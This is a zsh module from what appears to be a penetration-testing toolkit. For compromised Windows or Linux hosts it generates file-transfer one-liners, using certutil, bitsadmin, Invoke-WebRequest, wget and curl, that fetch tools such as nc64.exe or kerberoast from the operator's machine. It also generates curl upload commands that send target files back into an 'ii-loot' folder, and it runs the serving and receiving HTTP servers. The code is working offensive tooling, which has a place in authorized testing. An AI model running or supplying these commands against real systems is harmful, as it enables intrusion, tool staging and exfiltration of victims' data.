# ii-module: fast-http-cmdgen
# description: Fast HTTP file delivery; generates target commands and runs a local server

ii_fhc_resolve_var() {
  # Non-empty lowercase shell parameter first, then the live tmux ii_ value.
  local name="$1" val=''
  val="${(P)name:-}"
  if [[ -z "$val" && -n "${TMUX:-}" && $+commands[tmux] -eq 1 ]]; then
    val="$(tmux show-environment "ii_${name}" 2>/dev/null)" || val=''
    val="${val#ii_${name}=}"
  fi
  REPLY="$val"
}

ii_fhc_url_encode() {
  local text="$1" out='' char i
  for (( i = 0; i < ${#text}; i++ )); do
    char="${text:$i:1}"
    case "$char" in
      [a-zA-Z0-9._~-]) out+="$char" ;;
      ' ') out+='%20' ;;
      '#') out+='%23' ;;
      '?') out+='%3F' ;;
      '&') out+='%26' ;;
      *) out+="$char" ;;
    esac
  done
  REPLY="$out"
}

ii_fhc_port_status() {
  # Exit codes: 0 free, 2 in use (EADDRINUSE), 3 permission denied (EACCES), 4 other.
  python3 -c '
import socket, sys
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    sock.bind(("0.0.0.0", int(sys.argv[1])))
except OSError as exc:
    if exc.errno == 98:
        sys.exit(2)
    if exc.errno == 13:
        sys.exit(3)
    sys.exit(4)
finally:
    sock.close()
' "$1"
}

ii_fhc_pick_port() {
  # status is a read-only zsh special parameter; use port_status instead.
  local wanted="${1:-}" port port_status=0 reasons=''
  if [[ -n "$wanted" ]]; then
    ii_fhc_port_status "$wanted" || port_status=$?
    case "$port_status" in
      0) REPLY="$wanted"; return 0 ;;
      2) print -u2 -- "ii: fast-http-cmdgen: port $wanted is already in use"; return 1 ;;
      3) print -u2 -- "ii: fast-http-cmdgen: cannot bind port $wanted (permission denied)"; return 1 ;;
      *) print -u2 -- "ii: fast-http-cmdgen: cannot bind port $wanted"; return 1 ;;
    esac
  fi
  for port in 80 81 82 83 84; do
    port_status=0
    ii_fhc_port_status "$port" || port_status=$?
    case "$port_status" in
      0) REPLY="$port"; return 0 ;;
      2) reasons+="${reasons:+, }$port in use" ;;
      3) reasons+="${reasons:+, }$port permission denied" ;;
      *) reasons+="${reasons:+, }$port unavailable" ;;
    esac
  done
  print -u2 -- "ii: fast-http-cmdgen: no free port in 80-84 (${reasons})"
  return 1
}

# Build the per-shell transfer-method catalog for a direction. Sets
# II_FHC_CATALOG to LABEL<TAB>COMMAND entries in display order.
ii_fhc_build_catalog() {
  local shell_type="$1" dir="$2" d_url="$3" rfile="$4"
  typeset -g II_FHC_CATALOG=()
  if [[ "$dir" == up ]]; then
    case "$shell_type" in
      cmd)
        II_FHC_CATALOG+=("certutil"$'\t'"certutil.exe -urlcache -split -f \"${d_url}\" \"${rfile}\"")
        II_FHC_CATALOG+=("bitsadmin"$'\t'"bitsadmin.exe /transfer ii-download /download /priority normal \"${d_url}\" \"${rfile}\"")
        II_FHC_CATALOG+=("iwr"$'\t'"powershell.exe -NoProfile -Command \"Invoke-WebRequest -UseBasicParsing -Uri '${d_url}' -OutFile '${rfile}'\"")
        II_FHC_CATALOG+=("wget"$'\t'"wget.exe \"${d_url}\" -O \"${rfile}\"")
        II_FHC_CATALOG+=("curl"$'\t'"curl.exe -L \"${d_url}\" -o \"${rfile}\"")
        ;;
      powershell)
        II_FHC_CATALOG+=("iwr"$'\t'"Invoke-WebRequest -UseBasicParsing -Uri '${d_url}' -OutFile \"${rfile}\"")
        II_FHC_CATALOG+=("curl"$'\t'"curl.exe -L \"${d_url}\" -o \"${rfile}\"")
        ;;
      bash)
        II_FHC_CATALOG+=("wget"$'\t'"wget \"${d_url}\" -O \"${rfile}\"")
        II_FHC_CATALOG+=("curl"$'\t'"curl -L \"${d_url}\" -o \"${rfile}\"")
        ;;
    esac
  else
    case "$shell_type" in
      cmd|powershell) II_FHC_CATALOG+=("curl"$'\t'"curl.exe -F \"files=@${rfile}\" \"${d_url}\"") ;;
      bash) II_FHC_CATALOG+=("curl"$'\t'"curl -F \"files=@${rfile}\" \"${d_url}\"") ;;
    esac
  fi
}

ii_fhc_upload() {
  # Storage locals use _val suffixes so they do not shadow the globals that
  # ii_fhc_resolve_var looks up dynamically.
  local shell_type='' lfile_val='' rdir_val='' lport_val='' pic=0 pic_keyword=''
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --lfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --lfile needs a value'; return 2; }; lfile_val="$2"; shift ;;
      --rdir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --rdir needs a value'; return 2; }; rdir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      --pic) pic=1; if (( $# > 1 )) && [[ "$2" != --* ]]; then pic_keyword="$2"; shift; fi ;;
      *) print -u2 -- "ii: fast-http-cmdgen: unknown upload option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-http-cmdgen: usage: ii m fast-http-cmdgen upload --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N] [--pic [KEYWORD]]'
      return 2 ;;
    *) print -u2 -- "ii: fast-http-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fhc_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-http-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$lfile_val" ]]; then
    ii_fhc_resolve_var lfile
    lfile_val="$REPLY"
  fi
  if [[ -z "$lfile_val" ]]; then
    if ii_zsh_pick_local_file fast-http-cmdgen 'nc64:nc64*.exe' 'nc32:nc32*.exe' 'kerberoas:kerberoast*'; then
      lfile_val="$REPLY"
    else
      print -u2 -- 'ii: fast-http-cmdgen: no file selected'
      return 1
    fi
  fi
  [[ -f "$lfile_val" ]] || { print -u2 -- "ii: fast-http-cmdgen: lfile is not a regular file: $lfile_val"; return 1; }
  local file_name l_file_dir
  file_name="${lfile_val##*/}"
  l_file_dir="${lfile_val%/*}"
  [[ "$l_file_dir" == "$lfile_val" ]] && l_file_dir='.'

  local rdir_from_default=0
  if [[ -z "$rdir_val" ]]; then
    ii_fhc_resolve_var rdir
    rdir_val="$REPLY"
  fi
  if [[ -z "$rdir_val" ]]; then
    case "$shell_type" in
      cmd) rdir_val='%TEMP%' ;;
      powershell) rdir_val='$env:temp' ;;
      bash) rdir_val='/tmp' ;;
    esac
    rdir_from_default=1
  fi
  if (( rdir_from_default )) && [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
    print -r -- "target rdir: $rdir_val"
    if ii_pick_read_line 'confirm [Enter] or type new value> '; then
      [[ -n "$REPLY" ]] && rdir_val="$REPLY"
    fi
  fi

  local rfile rd
  case "$shell_type" in
    cmd|powershell) rfile="${rdir_val%\\}\\${file_name}" ;;
    bash)
      rd="${rdir_val%/}"
      [[ -n "$rd" ]] || rd='/'
      rfile="$rd/${file_name}"
      ;;
  esac

  if [[ -z "$lport_val" ]]; then
    ii_fhc_resolve_var lport
    lport_val="$REPLY"
  fi
  local port
  ii_fhc_pick_port "$lport_val" || return 1
  port="$REPLY"

  local url_name d_url header entry picked
  ii_fhc_url_encode "$file_name"
  url_name="$REPLY"
  d_url="http://${lhost_val}:${port}/${url_name}"
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  ii_fhc_build_catalog "$shell_type" up "$d_url" "$rfile"

  if (( pic )); then
    ii_pick_method fast-http-cmdgen "$pic_keyword" "${II_FHC_CATALOG[@]}" || return $?
    picked="$REPLY"
    if ii_zsh_clip_copy "$picked"; then print -r -- "copied ${II_PICK_METHOD_LABEL} to clipboard"
    else print -u2 -- 'ii: fast-http-cmdgen: clipboard copy failed; command follows'; print -r -- "$picked"; fi
  else
    if ii_zsh_color_enabled; then
      print -r -- $'\e[35m'"$header"$'\e[0m'
    else
      print -r -- "$header"
    fi
    for entry in "${II_FHC_CATALOG[@]}"; do print -r -- "${entry#*$'\t'}"; done
  fi

  (( $+commands[python3] )) || { print -u2 -- 'ii: fast-http-cmdgen: required command not found: python3'; return 1; }
  print -r -- ''
  print -r -- "serving ${l_file_dir} on 0.0.0.0:${port} (Ctrl-C to stop)"
  python3 -m http.server "$port" --bind 0.0.0.0 --directory "$l_file_dir"
}

ii_fhc_download() {
  local shell_type='' rfile_val='' ldir_val='' lport_val='' pic=0 pic_keyword=''
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --rfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --rfile needs a value'; return 2; }; rfile_val="$2"; shift ;;
      --ldir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --ldir needs a value'; return 2; }; ldir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-http-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      --pic) pic=1; if (( $# > 1 )) && [[ "$2" != --* ]]; then pic_keyword="$2"; shift; fi ;;
      *) print -u2 -- "ii: fast-http-cmdgen: unknown download option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-http-cmdgen: usage: ii m fast-http-cmdgen download --shell (cmd|powershell|bash) [--rfile PATH] [--ldir DIR] [--lport N] [--pic [KEYWORD]]'
      return 2 ;;
    *) print -u2 -- "ii: fast-http-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fhc_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-http-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$rfile_val" ]]; then
    ii_fhc_resolve_var rfile
    rfile_val="$REPLY"
  fi
  [[ -n "$rfile_val" ]] || { print -u2 -- 'ii: fast-http-cmdgen: rfile is required (target file path); use --rfile PATH'; return 1; }

  # A bare filename is joined with the shell-default target dir, confirmed when interactive.
  local rdir_default=''
  case "$shell_type" in
    cmd) rdir_default='%TEMP%' ;;
    powershell) rdir_default='$env:temp' ;;
    bash) rdir_default='/tmp' ;;
  esac
  # */* (not */) so absolute paths are not mistaken for bare filenames.
  if [[ "$rfile_val" != */* && "$rfile_val" != *\\* ]]; then
    case "$shell_type" in
      cmd|powershell) rfile_val="${rdir_default}\\${rfile_val}" ;;
      bash) rfile_val="${rdir_default}/${rfile_val}" ;;
    esac
    if [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
      print -r -- "target rfile: $rfile_val"
      if ii_pick_read_line 'confirm [Enter] or type new value> '; then
        [[ -n "$REPLY" ]] && rfile_val="$REPLY"
      fi
    fi
  fi

  local base="${rfile_val##*/}"
  base="${base##*\\}"

  if [[ -z "$ldir_val" ]]; then
    ii_fhc_resolve_var ldir
    ldir_val="$REPLY"
  fi
  if [[ -z "$ldir_val" ]]; then
    ldir_val="$(pwd)/ii-loot"
  fi

  if [[ -z "$lport_val" ]]; then
    ii_fhc_resolve_var lport
    lport_val="$REPLY"
  fi
  local port
  ii_fhc_pick_port "$lport_val" || return 1
  port="$REPLY"

  local d_url header entry picked
  d_url="http://${lhost_val}:${port}/upload"
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  ii_fhc_build_catalog "$shell_type" down "$d_url" "$rfile_val"

  if (( pic )); then
    ii_pick_method fast-http-cmdgen "$pic_keyword" "${II_FHC_CATALOG[@]}" || return $?
    picked="$REPLY"
    if ii_zsh_clip_copy "$picked"; then print -r -- "copied ${II_PICK_METHOD_LABEL} to clipboard"
    else print -u2 -- 'ii: fast-http-cmdgen: clipboard copy failed; command follows'; print -r -- "$picked"; fi
  else
    if ii_zsh_color_enabled; then
      print -r -- $'\e[35m'"$header"$'\e[0m'
    else
      print -r -- "$header"
    fi
    for entry in "${II_FHC_CATALOG[@]}"; do print -r -- "${entry#*$'\t'}"; done
  fi

  local us_bin landing
  if (( $+commands[uploadserver] )); then
    us_bin="${commands[uploadserver]}"
  elif [[ -x "${HOME}/.local/bin/uploadserver" ]]; then
    us_bin="${HOME}/.local/bin/uploadserver"
  else
    print -u2 -- 'ii: fast-http-cmdgen: required command not found: uploadserver'
    return 1
  fi

  mkdir -p -- "$ldir_val" || { print -u2 -- "ii: fast-http-cmdgen: cannot create ldir: $ldir_val"; return 1; }
  landing="$ldir_val"
  print -r -- ''
  print -r -- "receiving ${base} into ${landing} on 0.0.0.0:${port}; collisions auto-rename to \"<name> (N).ext\"; Ctrl-C to stop"
  "$us_bin" "$port" --bind 0.0.0.0 --directory "$landing"
}

ii_module_fast_http_cmdgen_run() {
  local subcommand="${1:-}"
  if [[ -z "$subcommand" ]]; then
    print -r -- 'usage: ii m fast-http-cmdgen upload   --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N] [--pic [KEYWORD]]'
    print -r -- '       ii m fast-http-cmdgen download --shell (cmd|powershell|bash) [--rfile PATH] [--ldir DIR] [--lport N] [--pic [KEYWORD]]'
    return 0
  fi
  shift
  case "$subcommand" in
    upload) ii_fhc_upload "$@" ;;
    download) ii_fhc_download "$@" ;;
    *) print -u2 -- "ii: fast-http-cmdgen: unknown subcommand: $subcommand"; return 2 ;;
  esac
}
